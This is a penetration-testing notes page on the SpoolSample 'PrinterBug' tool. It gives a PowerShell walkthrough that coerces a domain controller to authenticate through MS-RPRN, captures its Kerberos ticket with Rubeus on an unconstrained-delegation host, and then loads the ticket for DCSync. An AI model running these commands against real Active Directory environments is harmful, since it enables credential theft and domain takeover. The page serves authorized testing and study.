# SpoolSample

**Tags:** `#spoolsample` `#ntlmcoercion` `#msrprn` `#printerbug` `#unconstraineddelegation` `#activedirectory`

The original "PrinterBug" proof of concept (Lee Christensen, 2018): a Windows program that makes a remote host authenticate to a server you choose through MS-RPRN. It runs as the **current domain user**, so it's handy when you have a shell on a domain-joined host but no password. From Kali, use [[Tools/Lateral Movement/PrinterBug|printerbug.py]].

**Source:** https://github.com/leechristensen/SpoolSample
**Install:** build `MS-RPRN.sln` with Visual Studio. The repo has no prebuilt release and hasn't changed since 2018.

> [!note] **Checked 2026-12-22** by reading the tool's current source and running its help output. **Not run against a Windows target** (none here), so the attack results are from the source and Microsoft's documentation, not a lab.

---

## Stealing a DC's ticket through unconstrained delegation

You need admin on a host with unconstrained delegation (`SRV01` here) and Spooler running on the DC.

```powershell
# 0. Is Spooler running on the DC? A listing means yes; "path not found" means no
dir \\dc01.domain.local\pipe\spoolss

# 1. On SRV01, in an elevated shell: wait for tickets
.\Rubeus.exe monitor /interval:5 /filteruser:DC01$ /nowrap

# 2. In a second shell: coerce. Target first, capture host second, both as HOSTNAMES
.\SpoolSample.exe dc01.domain.local srv01.domain.local

# 3. Load the captured ticket, then DCSync
.\Rubeus.exe ptt /ticket:<base64>
```

> [!warning] **Use hostnames, not IPs.** Given an IP address, Windows falls back to NTLM, so no Kerberos ticket is sent and Rubeus shows nothing. This looks exactly like "the DC isn't vulnerable".

> [!note] **See also** — [[Services/Active Directory/Kerberos|Kerberos]] (unconstrained delegation), [[Tools/Lateral Movement/Rubeus|Rubeus]] (`monitor`, `ptt`), [[Tools/Lateral Movement/PrinterBug|PrinterBug]] (the same attack from Kali), [[Tools/Lateral Movement/Coercer|Coercer]].

---

*Created: 2026-07-27*
*Updated: 2026-12-22*
*Model: claude-opus-5-6*
